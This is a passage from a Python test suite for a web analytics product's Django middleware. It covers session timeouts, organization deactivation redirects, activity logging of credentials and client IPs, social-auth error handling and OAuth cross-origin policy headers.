    def test_org_specific_session_timeout_from_cache(self, mock_time):
        # Set org-specific timeout in cache
        cache.set(f"org_session_age:{self.organization.id}", 50)

        # Initial request sets session creation time
        response = self.client.get("/")
        self.assertEqual(response.status_code, 200)
        self.assertEqual(
            self.client.session.get(settings.SESSION_COOKIE_CREATED_AT_KEY),
            1704110400.0,
        )

        # Move forward past org timeout (51 seconds)
        mock_time.return_value = 1704110451.0  # 2024-01-01 12:00:51
        response = self.client.get("/")
        # Should redirect to login
        self.assertEqual(response.status_code, 302)
        self.assertEqual(
            response.headers["Location"],
            "/login?message=Your%20session%20has%20expired.%20Please%20log%20in%20again.",
        )

    @time_machine.travel("2024-01-01 12:00:00", tick=False)
    @patch("time.time", return_value=1704110400.0)  # 2024-01-01 12:00:00
    def test_session_timeout_after_switching_org_with_cache(self, mock_time):
        # Create another org with different timeout
        other_org = Organization.objects.create(name="Other Org", session_cookie_age=30)
        other_team = Team.objects.create(organization=other_org, name="Other Team")
        self.user.organizations.add(other_org)

        # Set cache for both orgs
        cache.set(f"org_session_age:{self.organization.id}", 50)
        cache.set(f"org_session_age:{other_org.id}", 30)

        # Initial request sets session creation time
        response = self.client.get("/")
        self.assertEqual(response.status_code, 200)
        self.assertEqual(
            self.client.session.get(settings.SESSION_COOKIE_CREATED_AT_KEY),
            1704110400.0,
        )

        # Switch to other team
        self.user.team = other_team
        self.user.current_team = other_team
        self.user.current_organization = other_org
        self.user.save()

        # Move forward 29 seconds (before new org's timeout)
        mock_time.return_value = 1704110429.0  # 2024-01-01 12:00:29
        response = self.client.get("/")
        self.assertEqual(response.status_code, 200)

        # Move forward 31 seconds (past new org's timeout)
        mock_time.return_value = 1704110431.0  # 2024-01-01 12:00:31
        response = self.client.get("/")
        self.assertEqual(response.status_code, 302)
        self.assertEqual(
            response.headers["Location"],
            "/login?message=Your%20session%20has%20expired.%20Please%20log%20in%20again.",
        )


class TestActiveOrganizationMiddleware(APIBaseTest):
    def test_active_organization_allows_request(self):
        self.organization.is_active = True
        self.organization.save()

        # API paths are skipped by middleware
        response = self.client.get("/api/users/@me/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["email"], self.user.email)

        # Non-API paths are checked
        response = self.client.get("/dashboard")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

    def test_api_paths_skipped_even_with_inactive_org(self):
        """API paths should be skipped by middleware regardless of org status"""
        self.organization.is_active = False
        self.organization.is_not_active_reason = "Test deactivation"
        self.organization.save()

        # API paths should work even with inactive org
        response = self.client.get("/api/users/@me/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

    def test_inactive_organization_redirects_non_api_paths(self):
        other_org = Organization.objects.create(name="Other Org", is_active=True)
        self.user.organizations.add(other_org)

        self.organization.is_active = False
        self.organization.is_not_active_reason = "Test deactivation"
        self.organization.save()

        # Non-API paths should redirect
        response = self.client.get("/dashboard")
        self.assertEqual(response.status_code, status.HTTP_302_FOUND)
        self.assertEqual(response.headers["Location"], "/organization-deactivated")

    def test_inactive_organization_allows_organization_deactivated_page(self):
        self.organization.is_active = False
        self.organization.is_not_active_reason = "Test deactivation"
        self.organization.save()

        # Should allow access to the deactivated page itself
        response = self.client.get("/organization-deactivated")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

    def test_logout_path_skipped(self):
        """Logout paths should be skipped by middleware"""
        self.organization.is_active = False
        self.organization.save()

        response = self.client.post("/logout/")
        # Logout may redirect (302 is normal), but should not redirect to organization-deactivated
        self.assertEqual(response.status_code, status.HTTP_302_FOUND)
        self.assertNotIn("organization-deactivated", response.headers.get("Location", ""))

    def test_unauthenticated_user_not_affected(self):
        self.client.logout()
        # API paths are skipped, so auth check happens in view
        response = self.client.get("/api/users/@me/")
        self.assertEqual(response.status_code, status.HTTP_401_UNAUTHORIZED)

        # Non-API paths are also skipped for unauthenticated users
        response = self.client.get("/dashboard")
        # Should redirect to login or show appropriate response
        self.assertIn(response.status_code, [status.HTTP_302_FOUND, status.HTTP_200_OK])

    @parameterized.expand(
        [
            ("/dashboard", status.HTTP_302_FOUND, "/organization-pending-deletion"),
            ("/some-page", status.HTTP_302_FOUND, "/organization-pending-deletion"),
            ("/organization-pending-deletion", status.HTTP_200_OK, None),
            ("/api/users/@me/", status.HTTP_200_OK, None),
        ]
    )
    def test_pending_deletion_routing(self, path, expected_status, expected_location):
        self.organization.is_pending_deletion = True
        self.organization.save()

        response = self.client.get(path)
        self.assertEqual(response.status_code, expected_status)
        if expected_location:
            self.assertEqual(response.headers["Location"], expected_location)

    @parameterized.expand(
        [
            ("deactivated_keeps_invites", "is_active", "/signup/{invite_id}", status.HTTP_200_OK),
            ("deactivated_keeps_billing", "is_active", "/organization/billing", status.HTTP_200_OK),
            ("deactivated_keeps_stripe_return", "is_active", "/billing/authorization_status", status.HTTP_200_OK),
            ("deactivated_keeps_partner_consent", "is_active", "/agentic/authorize", status.HTTP_200_OK),
            ("deactivated_keeps_app_context", "is_active", "/_app_context", status.HTTP_200_OK),
            ("pending_deletion_keeps_invites", "is_pending_deletion", "/signup/{invite_id}", status.HTTP_200_OK),
            ("pending_deletion_keeps_partner_consent", "is_pending_deletion", "/agentic/authorize", status.HTTP_200_OK),
            ("pending_deletion_keeps_app_context", "is_pending_deletion", "/_app_context", status.HTTP_200_OK),
            ("pending_deletion_drops_billing", "is_pending_deletion", "/organization/billing", status.HTTP_302_FOUND),
            (
                "pending_deletion_drops_stripe_return",
                "is_pending_deletion",
                "/billing/authorization_status",
                status.HTTP_302_FOUND,
            ),
        ]
    )
    def test_blocked_organization_page_access(
        self, _name: str, blocking_field: str, path_template: str, expected_status: int
    ) -> None:
        inviting_org = Organization.objects.create(name="Inviting Org")
        invite = OrganizationInvite.objects.create(organization=inviting_org, target_email=self.user.email)

        setattr(self.organization, blocking_field, blocking_field == "is_pending_deletion")
        self.organization.save()

        response = self.client.get(path_template.format(invite_id=invite.id))
        self.assertEqual(response.status_code, expected_status)

    def test_link_into_another_active_organization_loads(self):
        active_org = Organization.objects.create(name="Active Org")
        active_team = Team.objects.create(organization=active_org, name="Active Team")
        self.user.organizations.add(active_org)

        self.organization.is_active = False
        self.organization.save()

        response = self.client.get(f"/project/{active_team.pk}/dashboard")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

    def test_runs_after_the_middleware_that_switches_project(self):
        # The block check reads `current_organization`, so it only sees the organization a
        # `/project/<id>` URL names once AutoProjectMiddleware has switched the user into it.
        middleware = list(settings.MIDDLEWARE)
        self.assertLess(
            middleware.index("posthog.middleware.AutoProjectMiddleware"),
            middleware.index("posthog.middleware.ActiveOrganizationMiddleware"),
        )


_LOGIN_DATA = {"email": APIBaseTest.CONFIG_EMAIL, "password": APIBaseTest.CONFIG_PASSWORD}
_NO_ORGANIZATION_EMAIL = "no-organization@example.com"
_NO_ORGANIZATION_LOGIN_DATA = {"email": _NO_ORGANIZATION_EMAIL, "password": APIBaseTest.CONFIG_PASSWORD}


class TestActivityLoggingMiddleware(APIBaseTest):
    def setUp(self):
        super().setUp()
        from django.test import RequestFactory

        from posthog.middleware import ActivityLoggingMiddleware
        from posthog.models.activity_logging.utils import activity_storage

        self.activity_storage = activity_storage
        self.factory = RequestFactory()
        self.captured: dict[str, Any] = {}

        def get_response(request):
            self.captured["client"] = activity_storage.get_client()
            self.captured["user"] = activity_storage.get_user()
            self.captured["ip_address"] = activity_storage.get_ip_address()
            from django.http import HttpResponse

            return HttpResponse()

        self.middleware = ActivityLoggingMiddleware(get_response)

    @parameterized.expand(
        [
            ("the session authenticates", "unchanged", "session"),
            ("a later middleware rewraps the same user", "rewrapped", "session"),
            ("another class authenticates", "replaced", None),
        ]
    )
    def test_session_credential_applies_only_while_the_session_user_is_the_request_user(
        self, _name: str, request_user: str, expected_type: str | None
    ):
        from django.contrib.auth.models import AnonymousUser
        from django.http import HttpResponse
        from django.utils.functional import SimpleLazyObject

        from posthog.middleware import ActivityLoggingMiddleware

        def get_response(request):
            if request_user == "rewrapped":
                request.user = SimpleLazyObject(lambda: self.user)
            elif request_user == "replaced":
                # DRF writes the principal of the class that authenticated back onto the request.
                request.user = AnonymousUser()
            self.captured["credential"] = self.activity_storage.get_credential()
            return HttpResponse()

        request = self.factory.get("/")
        request.user = self.user
        ActivityLoggingMiddleware(get_response)(request)

        credential = self.captured["credential"]
        assert (credential.type if credential else None) == expected_type
        assert self.activity_storage.get_credential() is None

    @parameterized.expand(
        [
            ("session", "posthog.urls", "get", "/api/users/@me/", {}, "request_finished", "entry"),
            ("personal_api_key", "posthog.urls", "get", "/api/users/@me/", {}, "request_finished", None),
            ("session", __name__, "get", "/api/_raising_probe/", {}, "request_failed", "entry"),
            ("session", __name__, "get", "/api/_rotating_raising_probe/", {}, "request_failed", "entry"),
            ("session", "posthog.urls", "post", "/logout", {}, "request_finished", "entry"),
            (
                "session",
                "posthog.urls",
                "patch",
                "/api/users/@me/",
                {"current_password": APIBaseTest.CONFIG_PASSWORD, "password": "a_new_example_password"},
                "request_finished",
                "entry",
            ),
            ("anonymous", "posthog.urls", "post", "/api/login", _LOGIN_DATA, "request_finished", "exit"),
            (
                "anonymous",
                "posthog.urls",
                "post",
                "/api/login",
                _NO_ORGANIZATION_LOGIN_DATA,
                "request_finished",
                "exit",
            ),
            ("another_user_session", "posthog.urls", "post", "/api/login", _LOGIN_DATA, "request_finished", "exit"),
        ]
    )
    def test_request_log_names_the_credential(
        self,
        client_state: str,
        urlconf: str,
        method: str,
        path: str,
        data: dict[str, Any],
        event: str,
        logged_session: str | None,
    ) -> None:
        expected_id: object = None
        if client_state == "personal_api_key":
            self.client.logout()
            token = generate_random_token_personal()
            key = PersonalAPIKey.objects.create(
                user=self.user, label="Example key", secure_value=hash_key_value(token), scopes=["user:read"]
            )
            self.client.credentials(HTTP_AUTHORIZATION=f"Bearer {token}")
            expected_id = key.id
        elif client_state == "anonymous":
            self.client.logout()
            User.objects.create_user(_NO_ORGANIZATION_EMAIL, APIBaseTest.CONFIG_PASSWORD, first_name="")
        elif client_state == "another_user_session":
            self.client.force_login(User.objects.create_and_join(self.organization, "another@example.com", None))
        entry_session_key = self.client.session.session_key

        self.client.raise_request_exception = False
        with capture_logs() as logs, override_settings(ROOT_URLCONF=urlconf):
            getattr(self.client, method)(path, data)

        if logged_session is not None:
            session_key = entry_session_key if logged_session == "entry" else self.client.session.session_key
            assert session_key is not None
            expected_id = str(session_public_id(session_key))
        [entry] = [log for log in logs if log["event"] == event]
        expected_type = "personal_api_key" if client_state == "personal_api_key" else "session"
        assert (entry["credential_type"], entry["credential_id"]) == (expected_type, expected_id)

    def test_captures_x_posthog_client_header(self):
        request = self.factory.get("/", HTTP_X_POSTHOG_CLIENT="posthog-js/1.234.0")
        request.user = self.user
        self.middleware(request)
        self.assertEqual(self.captured["client"], "posthog-js/1.234.0")
        # Storage is cleared after the request finishes
        self.assertIsNone(self.activity_storage.get_client())

    def test_missing_header_leaves_client_unset(self):
        request = self.factory.get("/")
        request.user = self.user
        self.middleware(request)
        self.assertIsNone(self.captured["client"])

    def test_long_header_value_is_truncated(self):
        from posthog.models.activity_logging.utils import ACTIVITY_LOG_CLIENT_HEADER_MAX_LENGTH

        long_value = "x" * (ACTIVITY_LOG_CLIENT_HEADER_MAX_LENGTH * 4)
        request = self.factory.get("/", HTTP_X_POSTHOG_CLIENT=long_value)
        request.user = self.user
        self.middleware(request)
        self.assertEqual(self.captured["client"], "x" * ACTIVITY_LOG_CLIENT_HEADER_MAX_LENGTH)

    @parameterized.expand(
        [
            ("lowercase prefix", "scout:signals-scout-errors"),
            ("upper case prefix", "SCOUT:signals-scout-errors"),
            ("padded prefix", "  scout:signals-scout-errors  "),
        ]
    )
    def test_header_claiming_a_server_derived_prefix_is_dropped(self, _name: str, header_value: str):
        request = self.factory.get("/", HTTP_X_POSTHOG_CLIENT=header_value)
        request.user = self.user
        self.middleware(request)
        self.assertIsNone(self.captured["client"])

    def test_captures_ip_address_from_remote_addr(self):
        request = self.factory.get("/", REMOTE_ADDR="203.0.113.42")
        request.user = self.user
        self.middleware(request)
        self.assertEqual(self.captured["ip_address"], "203.0.113.42")
        # Storage is cleared after the request finishes
        self.assertIsNone(self.activity_storage.get_ip_address())

    def test_captures_ip_address_from_x_forwarded_for(self):
        request = self.factory.get(
            "/",
            HTTP_X_FORWARDED_FOR="198.51.100.7, 10.0.0.1",
            REMOTE_ADDR="10.0.0.1",
        )
        request.user = self.user
        self.middleware(request)
        # leftmost XFF entry wins
        self.assertEqual(self.captured["ip_address"], "198.51.100.7")

    def test_invalid_ip_stored_as_none(self):
        request = self.factory.get("/", REMOTE_ADDR="not-an-ip")
        request.user = self.user
        self.middleware(request)
        self.assertIsNone(self.captured["ip_address"])

    @parameterized.expand(
        [
            ("signed ip", _mcp_client_ip_headers(), [MCP_CLIENT_IP_KEY], MANAGED_PROXY_CLIENT_IP, "valid"),
            (
                "signed with an older key",
                _mcp_client_ip_headers("2001:db8::1", key=MCP_CLIENT_IP_OLD_KEY),
                [MCP_CLIENT_IP_KEY, MCP_CLIENT_IP_OLD_KEY],
                "2001:db8::1",
                "valid",
            ),
            (
                "signed with the managed proxy key",
                _mcp_client_ip_headers(key=MANAGED_PROXY_KEY),
                [MCP_CLIENT_IP_KEY],
                MCP_POD_IP,
                "bad_signature",
            ),
            ("no key configured", _mcp_client_ip_headers(), [], MCP_POD_IP, "not_configured"),
            (
                "expired timestamp",
                _mcp_client_ip_headers(timestamp=MANAGED_PROXY_NOW - 61),
                [MCP_CLIENT_IP_KEY],
                MCP_POD_IP,
                "timestamp_out_of_window",
            ),
            (
                "unsigned ip",
                {"HTTP_X_POSTHOG_MCP_CLIENT_IP": MANAGED_PROXY_CLIENT_IP},
                [MCP_CLIENT_IP_KEY],
                MCP_POD_IP,
                "invalid_input",
            ),
            ("no mcp headers", {}, [MCP_CLIENT_IP_KEY], MCP_POD_IP, None),
        ]
    )
    def test_mcp_signed_client_ip(
        self,
        _name: str,
        meta: dict[str, Any],
        signing_keys: list[str],
        expected_ip: str,
        expected_outcome: str | None,
    ) -> None:
        def verification_counts() -> dict[str, float]:
            return {
                outcome.value: REGISTRY.get_sample_value(
                    "posthog_mcp_client_ip_verifications_total", {"outcome": outcome.value}
                )
                or 0.0
                for outcome in SignedClientIPOutcome
            }

        def get_response(request: HttpRequest) -> HttpResponse:
            self.captured["ip_address"] = self.activity_storage.get_ip_address()
            self.captured["request_ip"] = get_ip_address(request)
            self.captured["leftover"] = [name for name in request.headers if name.lower().startswith("x-posthog-mcp")]
            return HttpResponse()

        request = self.factory.get("/", REMOTE_ADDR=MCP_POD_IP, **meta)
        request.user = self.user
        # An earlier middleware may read request.headers, which caches a snapshot of META.
        assert request.headers.get("x-posthog-mcp-client-ip") == meta.get("HTTP_X_POSTHOG_MCP_CLIENT_IP")
        counts_before = verification_counts()

        with self.settings(MCP_CLIENT_IP_SIGNING_KEYS=signing_keys), time_machine.travel(MANAGED_PROXY_NOW, tick=False):
            ActivityLoggingMiddleware(get_response)(request)

        assert self.captured["ip_address"] == expected_ip
        assert self.captured["request_ip"] == MCP_POD_IP
        assert self.captured["leftover"] == []
        assert getattr(request, "verified_mcp_client_ip", None) == (
            expected_ip if expected_outcome == "valid" else None
        )
        expected_counts = dict(counts_before)
        if expected_outcome:
            expected_counts[expected_outcome] += 1
        assert verification_counts() == expected_counts


class TestSocialAuthExceptionMiddleware(SimpleTestCase):
    CONFIG_AUTO_LOGIN = False

    def setUp(self):
        super().setUp()
        from django.test import RequestFactory

        from posthog.middleware import SocialAuthExceptionMiddleware

        self.middleware = SocialAuthExceptionMiddleware(lambda request: None)
        self.factory = RequestFactory()

    @parameterized.expand(
        [
            (
                "oauth_cancelled_on_complete",
                "/complete/google-oauth2/",
                AuthCanceled(_social_auth_backend(), "User cancelled"),
                "/login?error_code=oauth_cancelled",
            ),
            (
                "saml_sso_enforced",
                "/complete/saml/",
                AuthFailed(_social_auth_backend(), "saml_sso_enforced"),
                "/login?error_code=saml_sso_enforced",
            ),
            (
                "google_sso_enforced",
                "/complete/google-oauth2/",
                AuthFailed(_social_auth_backend(), "google_sso_enforced"),
                "/login?error_code=google_sso_enforced",
            ),
            (
                "github_sso_enforced",
                "/complete/github/",
                AuthFailed(_social_auth_backend(), "github_sso_enforced"),
                "/login?error_code=github_sso_enforced",
            ),
            (
                "gitlab_sso_enforced",
                "/complete/gitlab/",
                AuthFailed(_social_auth_backend(), "gitlab_sso_enforced"),
                "/login?error_code=gitlab_sso_enforced",
            ),
            (
                "generic_sso_enforced",
                "/complete/saml/",
                AuthFailed(_social_auth_backend(), "sso_enforced"),
                "/login?error_code=sso_enforced",
            ),
            (
                "access_blocked",
                "/complete/google-oauth2/",
                AuthFailed(_social_auth_backend(), "access_blocked"),
                "/login?error_code=access_blocked",
            ),
            (
                "oauth_state_missing",
                "/complete/google-oauth2/",
                AuthStateMissing(_social_auth_backend(), "state"),
                "/login?error_code=oauth_state_invalid",
            ),
            (
                "oauth_state_mismatch",
                "/complete/github/",
                AuthStateForbidden(_social_auth_backend()),
                "/login?error_code=oauth_state_invalid",
            ),
            (
                "expired_invite",
                "/complete/google-oauth2/",
                InviteExpiredException(),
                "/login?error_code=invalid_invite",
            ),
            (
                "invite_for_another_email",
                "/complete/google-oauth2/",
                ValidationError("This invite is intended for another email address.", code="invalid_recipient"),
                "/login?error_code=invite_email_mismatch",
            ),
            (
                "already_a_member",
                "/complete/google-oauth2/",
                ValidationError("You already are a member of this organization.", code="user_already_member"),
                "/login?error_code=invite_already_member",
            ),
            (
                "invite_email_already_in_org",
                "/complete/saml/",
                ValidationError("Another user with this email already belongs.", code="existing_email_address"),
                "/login?error_code=invite_email_taken",
            ),
            (
                "unknown_validation_code",
                "/complete/google-oauth2/",
                ValidationError("Something else.", code="something_else"),
                "/login?error_code=social_login_failure",
            ),
            (
                "provider_read_timeout",
                "/complete/google-oauth2/",
                requests.exceptions.ReadTimeout("Read timed out."),
                "/login?error_code=social_login_failure",
            ),
            (
                "provider_server_error",
                "/complete/github/",
                requests.exceptions.HTTPError(
                    "500 Server Error: Internal Server Error for url: https://example.com",
                    response=requests.Response(),
                ),
                "/login?error_code=social_login_failure",
            ),
        ]
    )
    def test_redirects_with_expected_url(self, _name, path, exception, expected_url):
        request = self.factory.get(path)
        response = self.middleware.process_exception(request, exception)

        self.assertIsNotNone(response)
        assert isinstance(response, HttpResponseRedirect)
        self.assertEqual(response.status_code, status.HTTP_302_FOUND)
        self.assertEqual(response.url, expected_url)

    @parameterized.expand(
        [
            (
                "signed_in_github_link",
                "/account-connected/github-login?provider=github",
                "/account-connected/github-login?provider=github&"
                + urlencode({"error": "impersonation_blocked", "error_message": IMPERSONATED_SOCIAL_LINK_ERROR}),
            ),
            (
                "other_flow",
                None,
                "/login?"
                + urlencode({"error_code": "social_login_failure", "error_detail": IMPERSONATED_SOCIAL_LINK_ERROR}),
            ),
        ]
    )
    def test_impersonation_refusal_returns_to_the_page_that_shows_it(self, _name, next_url, expected_url):
        request = self.factory.get("/complete/github/")
        session = SignedCookieSessionStore()
        if next_url:
            session["next"] = next_url
        request.session = session

        response = self.middleware.process_exception(
            request, AuthFailed(_social_auth_backend(), IMPERSONATED_SOCIAL_LINK_ERROR)
        )

        assert isinstance(response, HttpResponseRedirect)
        assert response.url == expected_url

    @parameterized.expand(
        [
            (
                "auth_failed_generic_on_complete",
                "/complete/saml/",
                AuthFailed(_social_auth_backend(), "SAML not configured for this user."),
            ),
            (
                "auth_missing_parameter_on_complete",
                "/complete/saml/",
                AuthMissingParameter(_social_auth_backend(), "email"),
            ),
            (
                "auth_failed_on_login_path",
                "/login/saml/",
                AuthFailed(_social_auth_backend(), "SAML not configured for this user."),
            ),
        ]
    )
    def test_redirects_with_social_login_failure(self, _name, path, exception):
        from urllib.parse import parse_qs, urlparse

        request = self.factory.get(path)
        response = self.middleware.process_exception(request, exception)

        self.assertIsNotNone(response)
        assert isinstance(response, HttpResponseRedirect)
        self.assertEqual(response.status_code, status.HTTP_302_FOUND)
        self.assertIn("error_code=social_login_failure", response.url)
        self.assertIn("error_detail=", response.url)

        parsed = urlparse(response.url)
        error_detail = parse_qs(parsed.query).get("error_detail", [""])[0]
        if isinstance(exception, AuthFailed):
            self.assertFalse(error_detail.startswith("Authentication failed: "))

    @parameterized.expand(
        [
            (
                "non_auth_exception_on_oauth_path",
                "/complete/saml/",
                ValueError("some random error"),
            ),
            (
                "auth_failed_on_non_oauth_path",
                "/api/some-endpoint/",
                AuthFailed(_social_auth_backend(), "some error"),
            ),
        ]
    )
    def test_returns_none_for_unhandled_cases(self, _name, path, exception):
        request = self.factory.get(path)
        response = self.middleware.process_exception(request, exception)

        self.assertIsNone(response)


@pytest.mark.parametrize(
    "path,query_string,session_next,expected_coop",
    [
        ("/connect/vercel/link", "", None, "unsafe-none"),
        ("/oauth/callback", "", None, "unsafe-none"),
        ("/login", "next=/connect/vercel/link", None, "unsafe-none"),
        ("/login", "next=/connect/vercel/link?session=abc", None, "unsafe-none"),
        ("/login", "", None, "same-origin"),
        ("/login", "next=/dashboard", None, "same-origin"),
        ("/login", "next=/connect/vercel/../../admin", None, "same-origin"),
        ("/some/other/path", "", None, "same-origin"),
        ("/login/google-oauth2/", "next=/connect/vercel/link", None, "unsafe-none"),
        ("/login/github/", "", None, "same-origin"),
        ("/login/github/", "next=/dashboard", None, "same-origin"),
        ("/complete/google-oauth2/", "code=x&state=y", "/connect/vercel/link", "unsafe-none"),
        ("/complete/google-oauth2/", "code=x&state=y", None, "same-origin"),
        ("/complete/google-oauth2/", "code=x&state=y", "/dashboard", "same-origin"),
        ("/signup", "next=/connect/vercel/link", None, "unsafe-none"),
        ("/signup", "", None, "same-origin"),
        ("/signup", "next=/dashboard", None, "same-origin"),
        ("/organization/confirm-creation", "next=/connect/vercel/link?session=abc", None, "unsafe-none"),
        ("/organization/confirm-creation", "next=/dashboard", None, "same-origin"),
        (
            "/verify_email/00000000-0000-0000-0000-000000000001",
            "next=/connect/vercel/link?session=abc",
            None,
            "unsafe-none",
        ),
        ("/verify_email/00000000-0000-0000-0000-000000000001", "next=/dashboard", None, "same-origin"),
        ("/complete/github-link/", "", None, "same-origin"),
        ("/complete/slack-link/", "", None, "same-origin"),
        ("/login/not-a-backend/", "", None, "same-origin"),
    ],
    ids=[
        "direct-oauth-vercel",
        "direct-oauth-callback",
        "login-next-oauth",
        "login-next-oauth-with-params",
        "login-no-next",
        "login-next-non-oauth",
        "login-next-path-traversal",
        "unrelated-path",
        "social-login-start-with-next",
        "social-login-start-plain",
        "social-login-start-non-oauth-next",
        "social-complete-session-oauth",
        "social-complete-no-session",
        "social-complete-session-non-oauth",
        "signup-next-oauth",
        "signup-no-next",
        "signup-next-non-oauth",
        "confirm-creation-next-oauth",
        "confirm-creation-next-non-oauth",
        "verify-email-next-oauth",
        "verify-email-next-non-oauth",
        "linking-complete-github",
        "linking-complete-slack",
        "login-unknown-backend",
    ],
)
def test_oauth_coop_middleware(path, query_string, session_next, expected_coop):
    from django.contrib.sessions.backends.signed_cookies import SessionStore
    from django.http import HttpResponse
    from django.test import RequestFactory

    from posthog.middleware import OAuthCoopMiddleware

    factory = RequestFactory()
    request = factory.get(path + ("?" + query_string if query_string else ""))
    if session_next is not None:
        session = SessionStore()
        session["next"] = session_next
        request.session = session

    def get_response(req):
        resp = HttpResponse("ok")
        resp["Cross-Origin-Opener-Policy"] = "same-origin"
        return resp

    middleware = OAuthCoopMiddleware(get_response)
    response = middleware(request)
    assert response["Cross-Origin-Opener-Policy"] == expected_coop


@parameterized.expand(
    [
        ("posthog/mcp-server v1", "mcp"),
        ("Mozilla/5.0", "web"),
        ("posthog/code", "posthog_code"),
    ]
)
def test_chqueries_middleware_tags_source(user_agent, expected_source):
    # Middleware only tags `source`. Product/feature are filled later by `add_fallback_query_tags`
    # in `sync_execute` based on scene/query_type — or surfaced via UntaggedQueryError if neither
    # is available. Tagging product=mcp here would mask genuinely untagged queries.
    from django.http import HttpResponse
    from django.test import RequestFactory

    from posthog.clickhouse.query_tagging import get_query_tags, reset_query_tags
    from posthog.middleware import CHQueries

    reset_query_tags()

    captured: dict = {}

    def get_response(req):
        tags = get_query_tags()
        captured["source"] = tags.source
        captured["product"] = tags.product
        captured["feature"] = tags.feature
        return HttpResponse("ok")

    factory = RequestFactory()
    request = factory.get("/api/projects/@current/query/", HTTP_USER_AGENT=user_agent)
    request.user = MagicMock(pk=1, is_authenticated=False)
    request.session = MagicMock(session_key="abc123")

    CHQueries(get_response)(request)

    assert captured["source"] == expected_source
    assert captured["product"] is None
    assert captured["feature"] is None


@parameterized.expand(
    [
        ("query_string", "get", "from-query"),
        ("urlencoded_form", "post_form", "from-form"),
        ("multipart_form", "post_multipart", None),
    ]
)
def test_chqueries_middleware_reads_client_query_id_without_parsing_multipart(
    _name: str, kind: str, expected_client_query_id: str | None
) -> None:
    from django.test import RequestFactory

    from posthog.clickhouse.query_tagging import reset_query_tags
    from posthog.middleware import CHQueries

    reset_query_tags()
    factory = RequestFactory()
    path = "/api/projects/@current/query/"
    if kind == "get":
        request = factory.get(path, {"client_query_id": "from-query"})
    elif kind == "post_form":
        request = factory.post(path, "client_query_id=from-form", content_type="application/x-www-form-urlencoded")
    else:
        request = factory.post(path, {"client_query_id": "from-multipart"})
    request.user = MagicMock(pk=1, is_authenticated=False)
    request.session = MagicMock(session_key="abc123")

    captured: dict[str, Any] = {}

    def get_response(req: HttpRequest) -> HttpResponse:
        captured["client_query_id"] = get_query_tags().client_query_id
        captured["body_readable"] = bool(req.body) or req.method == "GET"
        return HttpResponse("ok")

    CHQueries(get_response)(request)

    assert captured == {"client_query_id": expected_client_query_id, "body_readable": True}


def _http_request_id_probe(request: HttpRequest) -> HttpResponse:
    return HttpResponse(str(get_query_tags().http_request_id))


def _route_id_probe(request: HttpRequest, probe_id: int) -> HttpResponse:
    return HttpResponse(get_query_tags().route_id)


def _raising_probe(request: HttpRequest) -> HttpResponse:
    raise RuntimeError("probe")


def _rotating_raising_probe(request: HttpRequest) -> HttpResponse:
    request.session.cycle_key()
    raise RuntimeError("probe")


urlpatterns = [
    path("api/_http_request_id_probe/", _http_request_id_probe),
    path("api/_raising_probe/", _raising_probe),
    path("api/_rotating_raising_probe/", _rotating_raising_probe),
    path("api/_route_id_probe/<int:probe_id>/", _route_id_probe),
]


@pytest.mark.parametrize(
    "header_value,expected_tag",
    [
        pytest.param("0b8a6a4e-4c1f-4d2e-9a57-3f6f0f6c2b11", "0b8a6a4e-4c1f-4d2e-9a57-3f6f0f6c2b11", id="uuid"),
        # django-structlog binds the client's X-Request-ID header without checking that it is a UUID.
        pytest.param("not-a-uuid", "None", id="not_a_uuid"),
    ],
)
@override_settings(ROOT_URLCONF=__name__)
async def test_chqueries_middleware_tags_http_request_id_under_asgi(header_value, expected_tag):
    # AsyncClient runs settings.MIDDLEWARE through the ASGI handler, as production does.
    # There, django-structlog binds request_id on the event loop. CHQueries reads it from a worker thread.
    response = await AsyncClient().get("/api/_http_request_id_probe/", headers={"X-Request-ID": header_value})

    assert response.content.decode() == expected_tag
    if expected_tag == "None":
        assert "X-Request-ID" not in response.headers
    else:
        # Any API response, not only query ones, so frontend failure events can join the backend logs.
        assert response.headers["X-Request-ID"] == expected_tag


@override_settings(ROOT_URLCONF=__name__)
async def test_chqueries_middleware_tags_route_id_under_asgi() -> None:
    response = await AsyncClient().get("/api/_route_id_probe/1/")

    assert response.content.decode() == "api/_route_id_probe/<int:probe_id>/"


@pytest.mark.parametrize(
    "path,expected_event",
    [
        pytest.param("/api/_route_id_probe/1/", "request_finished", id="finished"),
        pytest.param("/api/_raising_probe/", "request_failed", id="failed"),
    ],
)
@override_settings(ROOT_URLCONF=__name__)
async def test_request_log_carries_duration_ms(path, expected_event) -> None:
    with capture_logs() as logs:
        await AsyncClient(raise_request_exception=False).get(path)

    [entry] = [log for log in logs if log["event"] == expected_event]
    assert isinstance(entry["duration_ms"], float)
    assert entry["duration_ms"] >= 0


@parameterized.expand(
    [
        ("ids_templated", "/api/projects/123/feature_flags/456/", "api/projects/{project_id}/feature_flags/{pk}/"),
        (
            "format_suffix_folded",
            "/api/projects/123/feature_flags/456.json",
            "api/projects/{project_id}/feature_flags/{pk}/",
        ),
        ("optional_suffix_dropped", "/api/signup", "api/signup/"),
        ("api_404_catch_all", "/api/this_does_not_exist/123/", "unmatched"),
        ("unresolved", None, "unmatched"),
    ]
)
def test_request_route_is_a_bounded_template(name, path, expected):
    request = HttpRequest()
    request.resolver_match = resolve(path) if path else None

    assert request_route(request) == expected


@parameterized.expand(
    [
        ("api_path_emits", "/api/projects/@current/query/", True),
        ("api_capture_excluded", "/api/projects/@current/capture/", False),
        ("non_api_path_excluded", "/login", False),
    ]
)
def test_chqueries_middleware_api_latency_histogram_scope(name, path, should_emit):
    from django.http import HttpResponse
    from django.test import RequestFactory

    from prometheus_client import REGISTRY

    from posthog.middleware import CHQueries

    labels = {
        "view": "project_query-list",
        "route": "api/projects/{team_id}/query/",
        "method": "GET",
        "source": "web",
        "access_method": "",
        "status_class": "2xx",
    }

    def sample_count() -> float:
        return REGISTRY.get_sample_value("posthog_api_requests_latency_seconds_count", labels=labels) or 0.0

    before = sample_count()

    request = RequestFactory().get(path)
    request.resolver_match = resolve(request.path)
    request.user = MagicMock(pk=1, is_authenticated=False)
    request.session = MagicMock(session_key="abc123")

    CHQueries(lambda r: HttpResponse("ok"))(request)

    delta = sample_count() - before
    expected = 1.0 if should_emit else 0.0
    assert delta == expected, f"{name}: expected delta {expected}, got {delta}"


@parameterized.expand(
    [
        ("source_mcp", "posthog/mcp-server v1", None, "mcp", ""),
